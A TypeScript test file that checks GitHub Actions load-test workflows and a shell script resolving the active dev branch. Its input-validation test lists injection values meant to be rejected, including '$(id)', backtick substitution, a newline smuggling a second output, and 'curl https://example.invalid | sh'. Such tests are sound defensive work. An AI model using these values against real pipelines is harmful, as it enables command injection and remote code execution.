import { execFileSync } from 'node:child_process';
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

import { expectedActionUse } from './github-action-pins';
import { loadWorkflow } from './workflow-test-utils';

// load-test-dev.yml runs the CI Verify load-test profiles weekly against the
// active dev/vX.Y line. Scheduled workflows only fire from the default branch,
// so the dev line is resolved at run time by scripts/resolve-dev-line.sh, which
// is executed for real below with a stubbed `git`.
const workflowsDir = fileURLToPath(new URL('../workflows', import.meta.url));
const devPath = join(workflowsDir, 'load-test-dev.yml');
const reusablePath = join(workflowsDir, 'load-test.yml');
const ciVerifyPath = join(workflowsDir, 'ci-verify.yml');
const resolverPath = fileURLToPath(new URL('../../scripts/resolve-dev-line.sh', import.meta.url));

const hardenRunner = 'step-security/harden-runner@aebdcf6156ab6691adf63218240e476564a1ed4c';

// Same stub as crowdin-base-branch-resolver.test.ts: only the one subcommand
// the resolver calls, 'ls-remote --heads origin <pattern>'.
const stubGitScript = `#!/usr/bin/env bash
if [ "\${1:-}" = "ls-remote" ]; then
  if [ -n "\${FAKE_GIT_LS_REMOTE_EXIT:-}" ] && [ "\${FAKE_GIT_LS_REMOTE_EXIT}" != "0" ]; then
    echo "fatal: unable to access 'origin': stubbed network failure" >&2
    exit "\${FAKE_GIT_LS_REMOTE_EXIT}"
  fi
  printf '%s' "\${FAKE_GIT_LS_REMOTE_OUTPUT:-}"
  exit 0
fi
echo "stub git: unsupported invocation: $*" >&2
exit 127
`;

interface ResolverResult {
  status: number;
  stdout: string;
  stderr: string;
  output: Record<string, string>;
}

function runResolver(options: {
  lsRemoteOutput?: string;
  lsRemoteExit?: number;
  defaultBranch?: string;
  requestedRef?: string;
}): ResolverResult {
  const workdir = mkdtempSync(join(tmpdir(), 'resolve-dev-line-'));
  try {
    const stubDir = join(workdir, 'bin');
    mkdirSync(stubDir);
    writeFileSync(join(stubDir, 'git'), stubGitScript, { mode: 0o755 });
    chmodSync(join(stubDir, 'git'), 0o755);

    const outputPath = join(workdir, 'github_output');
    writeFileSync(outputPath, '');

    const env: NodeJS.ProcessEnv = {
      PATH: `${stubDir}:${process.env.PATH ?? ''}`,
      DEFAULT_BRANCH: options.defaultBranch ?? 'main',
      GITHUB_OUTPUT: outputPath,
      FAKE_GIT_LS_REMOTE_OUTPUT: options.lsRemoteOutput ?? '',
    };
    if (options.requestedRef !== undefined) {
      env.REQUESTED_REF = options.requestedRef;
    }
    if (options.lsRemoteExit !== undefined) {
      env.FAKE_GIT_LS_REMOTE_EXIT = String(options.lsRemoteExit);
    }

    let status = 0;
    let stdout = '';
    let stderr = '';
    try {
      stdout = execFileSync('bash', [resolverPath], { env, encoding: 'utf8', stdio: 'pipe' });
    } catch (error) {
      const execError = error as { status?: number; stdout?: string; stderr?: string };
      status = execError.status ?? 1;
      stdout = execError.stdout ?? '';
      stderr = execError.stderr ?? '';
    }

    const output: Record<string, string> = {};
    for (const line of readFileSync(outputPath, 'utf8').split('\n')) {
      const eq = line.indexOf('=');
      if (eq === -1) continue;
      output[line.slice(0, eq)] = line.slice(eq + 1);
    }

    return { status, stdout, stderr, output };
  } finally {
    rmSync(workdir, { recursive: true, force: true });
  }
}

// Expands one cron field (`*`, lists, ranges, steps) into the values it fires
// on, or null when it uses syntax this helper doesn't evaluate (names, `?`, ...).
function expandCronField(field: string, min: number, max: number): Set<number> | null {
  const values = new Set<number>();
  for (const part of field.split(',')) {
    const match = /^(\*|\d+(?:-\d+)?)(?:\/(\d+))?$/.exec(part);
    if (!match) return null;
    const [, range, stepText] = match;
    const step = stepText === undefined ? 1 : Number(stepText);
    if (step < 1) return null;

    let start: number;
    let end: number;
    if (range === '*') {
      start = min;
      end = max;
    } else if (range.includes('-')) {
      [start, end] = range.split('-').map(Number);
    } else {
      start = Number(range);
      end = stepText === undefined ? start : max;
    }
    if (start < min || end > max || start > end) return null;
    for (let value = start; value <= end; value += step) values.add(value);
  }
  return values;
}

// True when the cron expression fires on Wednesday at 05:00 UTC. Complex
// expressions (non-`*` day-of-month or month, named fields) fall back to a
// conservative check: overlap only when the minute is a literal 0 and the hour
// covers 5.
function firesWednesdayAtFive(cron: string): boolean {
  const fields = cron.trim().split(/\s+/);
  if (fields.length !== 5) return false;
  const [minute, hour, dayOfMonth, month, dayOfWeek] = fields;

  const minutes = expandCronField(minute, 0, 59);
  const hours = expandCronField(hour, 0, 23);
  const weekdays = expandCronField(dayOfWeek, 0, 7);
  if (weekdays?.has(7)) weekdays.add(0);

  if (minutes && hours && weekdays && dayOfMonth === '*' && month === '*') {
    return minutes.has(0) && hours.has(5) && weekdays.has(3);
  }
  return minute === '0' && (hours?.has(5) ?? false);
}

describe('firesWednesdayAtFive', () => {
  test.each([
    ['0 5 * * 3', true],
    ['0 5 * * 3,5', true],
    ['0 5 * * 1-5', true],
    ['0 */5 * * 3', true],
    ['0 5 * * *', true],
    ['*/30 3-6 * * 3', true],
    ['0 5 * * 0', false],
    ['0 5 * * 7', false],
    ['0 6 * * 3', false],
    ['30 5 * * 3', false],
    ['0 5 * * 4-6', false],
    ['0 6 * * 0', false],
    ['30 6 * * 1', false],
    // Too complex to evaluate: overlap only for a literal minute 0 covering hour 5.
    ['0 5 1 * 3', true],
    ['0 5 * JAN 2', true],
    ['15 5 1 * 3', false],
  ])('%s -> %s', (cron, expected) => {
    expect(firesWednesdayAtFive(cron)).toBe(expected);
  });

  test('treats 0 and 7 as Sunday', () => {
    expect(firesWednesdayAtFive('0 5 * * 0,3')).toBe(true);
    expect(firesWednesdayAtFive('0 5 * * 7')).toBe(false);
  });
});

describe('scripts/resolve-dev-line.sh dev line resolution', () => {
  test('picks the highest dev/vX.Y numerically, so dev/v1.10 beats dev/v1.9', () => {
    const result = runResolver({
      lsRemoteOutput: [
        'aaaaaaa\trefs/heads/dev/v1.6',
        'bbbbbbb\trefs/heads/dev/v1.9',
        'ccccccc\trefs/heads/dev/v1.10',
        'ddddddd\trefs/heads/main',
        'eeeeeee\trefs/heads/dev/v2.0-experiment',
        'fffffff\trefs/heads/dev/vNext',
      ].join('\n'),
    });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('dev/v1.10');
  });

  test('ignores nested refs that only end in refs/heads/dev/vX.Y', () => {
    const result = runResolver({
      lsRemoteOutput: [
        'aaaaaaa\trefs/heads/dev/v1.9',
        'bbbbbbb\trefs/heads/archive/refs/heads/dev/v9.9',
        'ccccccc\trefs/heads/dev/v1.8',
      ].join('\n'),
    });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('dev/v1.9');
  });

  test('falls back to the default branch when only a nested dev ref exists', () => {
    const result = runResolver({
      lsRemoteOutput: 'bbbbbbb\trefs/heads/archive/refs/heads/dev/v9.9\n',
      defaultBranch: 'main',
    });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('main');
  });

  test('resolves the active line when only one dev branch exists', () => {
    const result = runResolver({ lsRemoteOutput: 'aaaaaaa\trefs/heads/dev/v1.9\n' });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('dev/v1.9');
  });

  test('falls back to the default branch when origin has no dev/vX.Y branch', () => {
    const result = runResolver({
      lsRemoteOutput: 'deadbeef\trefs/heads/main\ncafef00d\trefs/heads/feature/something\n',
      defaultBranch: 'main',
    });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('main');
  });

  test('falls back to the default branch when ls-remote lists nothing at all', () => {
    const result = runResolver({ lsRemoteOutput: '', defaultBranch: 'trunk' });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('trunk');
  });

  test('a failing ls-remote fails the step instead of silently testing the default branch', () => {
    const result = runResolver({ lsRemoteExit: 128, defaultBranch: 'main' });

    expect(result.status).not.toBe(0);
    expect(result.output.name).toBeUndefined();
  });
});

describe('scripts/resolve-dev-line.sh explicit ref validation', () => {
  test.each(['dev/v1.9', 'dev/v1.10', 'dev/v12.345', 'main'])('accepts %s as given', (ref) => {
    const result = runResolver({
      requestedRef: ref,
      // If the script consulted origin for an explicit ref, this would fail it.
      lsRemoteExit: 128,
    });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe(ref);
  });

  test.each([
    ['a feature branch', 'feature/load-test'],
    ['a release branch', 'release/v1.9.0'],
    ['a full ref', 'refs/heads/main'],
    ['a major-only dev line', 'dev/v1'],
    ['a patch-level dev line', 'dev/v1.9.1'],
    ['a prerelease suffix', 'dev/v1.9-rc.1'],
    ['a trailing path segment', 'dev/v1.9/extra'],
    ['a parent traversal', 'dev/../main'],
    ['a shell command substitution', 'dev/v1.9$(id)'],
    ['a shell command separator', 'dev/v1.9; curl https://example.invalid | sh'],
    ['a backtick substitution', 'dev/v1.9`id`'],
    ['a trailing newline smuggling a second output line', 'dev/v1.9\nname=evil'],
    ['a leading newline', '\nmain'],
    ['a workflow command', '::set-env name=X::y'],
    ['a case variant', 'Main'],
    ['whitespace padding', ' main'],
  ])('rejects %s', (_label, ref) => {
    const result = runResolver({
      requestedRef: ref,
      lsRemoteOutput: 'aaaaaaa\trefs/heads/dev/v1.9\n',
    });

    expect(result.status).not.toBe(0);
    // Nothing reaches the job output, so nothing downstream can use it.
    expect(result.output.name).toBeUndefined();
    // The untrusted value is never echoed back into a workflow command.
    expect(result.stdout).toContain('::error::');
    // ' main' and '\nmain' trim to a word the fixed message itself contains.
    if (ref.trim() !== 'main') {
      expect(result.stdout).not.toContain(ref.trim());
      expect(result.stderr).not.toContain(ref.trim());
    }
  });

  test('an empty requested ref means resolve, as a scheduled run does', () => {
    const result = runResolver({
      requestedRef: '',
      lsRemoteOutput: 'aaaaaaa\trefs/heads/dev/v1.8\nbbbbbbb\trefs/heads/dev/v1.9\n',
    });

    expect(result.status).toBe(0);
    expect(result.output.name).toBe('dev/v1.9');
  });
});

describe('load-test-dev.yml', () => {
  const workflow = loadWorkflow(devPath);
  const source = readFileSync(devPath, 'utf8');

  test('runs weekly on Wednesday 05:00 UTC and on dispatch only', () => {
    expect(workflow.on?.schedule).toStrictEqual([{ cron: '0 5 * * 3' }]);
    expect(Object.keys(workflow.on ?? {}).sort()).toStrictEqual(['schedule', 'workflow_dispatch']);
  });

  test('its schedule slot collides with no other workflow', () => {
    const crons = readdirSync(workflowsDir)
      .filter((file) => file.endsWith('.yml'))
      .flatMap((file) =>
        (loadWorkflow(join(workflowsDir, file)).on?.schedule ?? []).map((entry) => ({
          file,
          cron: entry.cron,
        })),
      );

    // Exact string for this workflow's own schedule, overlap for everyone else.
    expect(
      crons.filter(({ file }) => file === 'load-test-dev.yml').map(({ cron }) => cron),
    ).toStrictEqual(['0 5 * * 3']);

    const overlapping = crons
      .filter(({ file }) => file !== 'load-test-dev.yml')
      .filter(({ cron }) => firesWednesdayAtFive(cron))
      .map(({ file, cron }) => `${file}: ${cron}`);
    expect(overlapping).toStrictEqual([]);

    // CI Verify's own full sweep stays on Sunday 06:00 and Monday 06:30 UTC.
    expect(
      crons
        .filter(({ file }) => file === 'ci-verify.yml')
        .map(({ cron }) => cron)
        .sort(),
    ).toStrictEqual(['0 6 * * 0', '30 6 * * 1']);
  });

  test('dispatch takes one optional ref input', () => {
    const dispatch = workflow.on?.workflow_dispatch as {
      inputs?: Record<string, { required?: boolean; type?: string; default?: string }>;
    };

    expect(Object.keys(dispatch.inputs ?? {})).toStrictEqual(['ref']);
    expect(dispatch.inputs?.ref).toMatchObject({ required: false, type: 'string', default: '' });
  });

  test('is read-only at workflow level, and only the dispatch job can write actions', () => {
    const parsed = workflow as { permissions?: Record<string, string> };

    expect(parsed.permissions).toStrictEqual({ contents: 'read' });
    expect(Object.keys(workflow.jobs ?? {})).toStrictEqual(['resolve', 'dispatch']);
    expect(workflow.jobs?.resolve?.permissions).toStrictEqual({ contents: 'read' });
    expect(workflow.jobs?.dispatch?.permissions).toStrictEqual({ actions: 'write' });
  });

  test('serializes runs in its own concurrency group without cancelling the weekly run', () => {
    const parsed = workflow as {
      concurrency?: { group?: string; 'cancel-in-progress'?: boolean };
    };

    expect(parsed.concurrency?.group).toBe('load-test-dev');
    expect(parsed.concurrency?.['cancel-in-progress']).toBe(false);
  });

  test('the resolve job hardens the runner, keeps no credentials and passes input through env', () => {
    const job = workflow.jobs?.resolve;
    const steps = job?.steps ?? [];

    expect(steps[0]).toMatchObject({ uses: hardenRunner, with: { 'egress-policy': 'block' } });

    const checkout = steps.find((step) => step.uses?.startsWith('actions/checkout@'));
    expect(checkout?.uses).toBe(expectedActionUse('actions/checkout'));
    expect(checkout?.with?.['persist-credentials']).toBe(false);
    expect(checkout?.with?.['sparse-checkout']).toBe('scripts/resolve-dev-line.sh');

    const resolve = steps.find((step) => step.id === 'resolve');
    expect(resolve?.env).toStrictEqual({
      REQUESTED_REF: '${{ inputs.ref }}',
      DEFAULT_BRANCH: '${{ github.event.repository.default_branch }}',
    });
    expect(resolve?.run).toBe('bash scripts/resolve-dev-line.sh');
    expect(job?.outputs).toStrictEqual({ ref: '${{ steps.resolve.outputs.name }}' });
  });

  test('no run block interpolates an expression', () => {
    const interpolated = Object.entries(workflow.jobs ?? {}).flatMap(([jobId, job]) =>
      (job.steps ?? [])
        .filter((step) => step.run?.includes('${{'))
        .map((step) => `${jobId}/${step.name}`),
    );

    expect(interpolated).toStrictEqual([]);
    expect(source).not.toMatch(/run:[^\n]*\$\{\{\s*inputs\./);
  });

  test('does not call load-test.yml as a reusable workflow or check out the dev line', () => {
    for (const [jobId, job] of Object.entries(workflow.jobs ?? {})) {
      expect(job.uses, jobId).toBeUndefined();
      for (const step of job.steps ?? []) {
        expect(step.with?.ref, `${jobId}/${step.name}`).toBeUndefined();
      }
    }
    expect(source).not.toMatch(/^\s*uses:\s*\.\/\.github\/workflows\//m);
    expect(source).not.toContain('zizmor: ignore');
  });

  test('the dispatch job hardens the runner, needs no checkout and has the resolved ref in env only', () => {
    const job = workflow.jobs?.dispatch;
    const steps = job?.steps ?? [];

    expect(job?.needs).toStrictEqual(['resolve']);
    expect(job?.if).toBeUndefined();
    expect(steps[0]).toMatchObject({ uses: hardenRunner, with: { 'egress-policy': 'block' } });
    expect(steps.some((step) => step.uses?.startsWith('actions/checkout@'))).toBe(false);

    const dispatch = steps.find((step) => step.run?.includes('gh workflow run'));
    expect(dispatch?.env).toStrictEqual({
      GH_TOKEN: '${{ github.token }}',
      REF: '${{ needs.resolve.outputs.ref }}',
      GH_TELEMETRY: 'false',
    });
    expect(dispatch?.run).not.toContain('${{');
  });

  test('dispatches load-test.yml once per profile on the resolved ref', () => {
    const run = workflow.jobs?.dispatch?.steps?.find((step) =>
      step.run?.includes('gh workflow run'),
    )?.run;

    const commands = (run ?? '')
      .split('\n')
      .map((line) => line.trim())
      .filter((line) => line.startsWith('gh '));

    expect(commands).toStrictEqual([
      'gh workflow run load-test.yml --repo "$GITHUB_REPOSITORY" --ref "$REF" -f profile=ci',
      'gh workflow run load-test.yml --repo "$GITHUB_REPOSITORY" --ref "$REF" -f profile=behavior',
    ]);
  });

  test('the resolver script is executable and the workflow it dispatches exists', () => {
    expect(existsSync(reusablePath)).toBe(true);
    expect(existsSync(resolverPath)).toBe(true);
    expect(statSync(resolverPath).mode & 0o111).not.toBe(0);
  });
});

describe('load-test.yml', () => {
  const workflow = loadWorkflow(reusablePath);
  const source = readFileSync(reusablePath, 'utf8');
  const jobs = Object.entries(workflow.jobs ?? {});

  test('is callable and dispatchable, each with a required profile and no ref input', () => {
    expect(Object.keys(workflow.on ?? {}).sort()).toStrictEqual([
      'workflow_call',
      'workflow_dispatch',
    ]);

    const call = workflow.on?.workflow_call as {
      inputs?: Record<string, { required?: boolean; type?: string; default?: string }>;
      secrets?: unknown;
    };
    expect(Object.keys(call.inputs ?? {})).toStrictEqual(['profile']);
    expect(call.inputs?.profile).toMatchObject({ required: true, type: 'string' });
    expect(call.secrets).toBeUndefined();

    const dispatch = workflow.on?.workflow_dispatch as {
      inputs?: Record<
        string,
        { required?: boolean; type?: string; default?: string; options?: string[] }
      >;
    };
    expect(Object.keys(dispatch.inputs ?? {})).toStrictEqual(['profile']);
    expect(dispatch.inputs?.profile).toMatchObject({
      required: true,
      type: 'choice',
      default: 'ci',
      options: ['ci', 'behavior'],
    });
  });

  test('defines one job per profile, gated on the profile input', () => {
    expect(jobs.map(([jobId]) => jobId)).toStrictEqual(['ci', 'behavior']);
    expect(workflow.jobs?.ci?.if).toBe("${{ inputs.profile == 'ci' }}");
    expect(workflow.jobs?.behavior?.if).toBe("${{ inputs.profile == 'behavior' }}");
  });

  test('is read-only, with no concurrency group that could cancel its caller', () => {
    const parsed = workflow as { permissions?: Record<string, string>; concurrency?: unknown };

    expect(parsed.permissions).toStrictEqual({ contents: 'read' });
    expect(parsed.concurrency).toBeUndefined();
    for (const [jobId, job] of jobs) {
      expect(job.permissions, jobId).toStrictEqual({ contents: 'read' });
      expect(job as { concurrency?: unknown }, jobId).not.toHaveProperty('concurrency');
    }
  });

  test('every job hardens the runner and checks out the triggering commit without persisting credentials', () => {
    for (const [jobId, job] of jobs) {
      const steps = job.steps ?? [];
      expect(steps[0], jobId).toMatchObject({ uses: hardenRunner });

      const checkouts = steps.filter((step) => step.uses?.startsWith('actions/checkout@'));
      expect(checkouts, jobId).toHaveLength(1);
      expect(checkouts[0]?.uses, jobId).toBe(expectedActionUse('actions/checkout'));
      expect(checkouts[0]?.with, jobId).toMatchObject({ 'persist-credentials': false });
    }
  });

  test('carries the same npm env as ci-verify.yml, which a called workflow does not inherit', () => {
    const npmEnv = (path: string) =>
      Object.fromEntries(
        Object.entries((loadWorkflow(path) as { env?: Record<string, unknown> }).env ?? {}).filter(
          ([key]) => key.startsWith('NPM_CONFIG_'),
        ),
      );

    const expected = npmEnv(ciVerifyPath);
    expect(Object.keys(expected).sort()).toStrictEqual([
      'NPM_CONFIG_AUDIT',
      'NPM_CONFIG_FETCH_RETRIES',
      'NPM_CONFIG_FETCH_TIMEOUT',
      'NPM_CONFIG_FUND',
    ]);
    expect(npmEnv(reusablePath)).toStrictEqual(expected);
  });

  test('no checkout takes a ref, so a run never executes another branch', () => {
    const checkouts = jobs.flatMap(([jobId, job]) =>
      (job.steps ?? [])
        .filter((step) => step.uses?.startsWith('actions/checkout@'))
        .map((step) => ({ jobId, step })),
    );

    expect(checkouts.length).toBeGreaterThan(0);
    for (const { jobId, step } of checkouts) {
      expect(step.with, jobId).not.toHaveProperty('ref');
      expect(step.with, jobId).not.toHaveProperty('repository');
    }
    expect(source).not.toMatch(/inputs\.ref/);
  });

  test('inputs.profile is the only input the jobs read, and it never reaches a run block', () => {
    const interpolated = jobs.flatMap(([jobId, job]) =>
      (job.steps ?? [])
        .filter((step) => /\$\{\{\s*inputs\./.test(step.run ?? ''))
        .map((step) => `${jobId}/${step.name}`),
    );

    expect(interpolated).toStrictEqual([]);
    expect(source).not.toMatch(/run:[^\n]*\$\{\{\s*inputs\./);
  });
});

describe('ci-verify.yml still runs the load tests on the same triggers', () => {
  const ciVerify = loadWorkflow(ciVerifyPath);

  test('both jobs still gate on dispatch or a push to main/release and run after build', () => {
    for (const jobId of ['load-test-ci', 'load-test-behavior']) {
      const job = ciVerify.jobs?.[jobId];

      expect(job?.if, jobId).toBe(
        "github.event_name == 'workflow_dispatch' || (github.event_name == 'push' && (github.ref == 'refs/heads/main' || startsWith(github.ref, 'refs/heads/release/')))",
      );
      expect(job?.needs, jobId).toStrictEqual(['build']);
      expect(job?.uses, jobId).toBe('./.github/workflows/load-test.yml');
    }
  });

  test('ci-timing still waits on both', () => {
    const needs = ciVerify.jobs?.['ci-timing']?.needs;

    expect(needs).toEqual(expect.arrayContaining(['load-test-ci', 'load-test-behavior']));
  });
});
